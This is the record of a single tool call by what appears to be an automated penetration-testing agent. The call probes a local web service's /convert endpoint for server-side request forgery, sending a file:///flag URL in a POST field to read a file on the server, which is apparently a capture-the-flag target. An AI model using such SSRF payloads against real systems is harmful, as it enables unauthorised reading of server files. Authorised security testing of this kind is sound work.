# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用do_http_request逐个测试file://协议SSRF读文件

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察file://是否返回文件内容或错误差异","directly_call_identifier":"ssrf_file_protocol_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"url=file:///flag\u0026markdown_text=test","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32817/convert"},"human_readable_thought":"用do_http_request逐个测试file://协议SSRF读文件","identifier":"ssrf_file_protocol_test","next_movements":[{"id":"ssrf_file_protocol","op":"doing"}],"server_name":"yakit"}
```

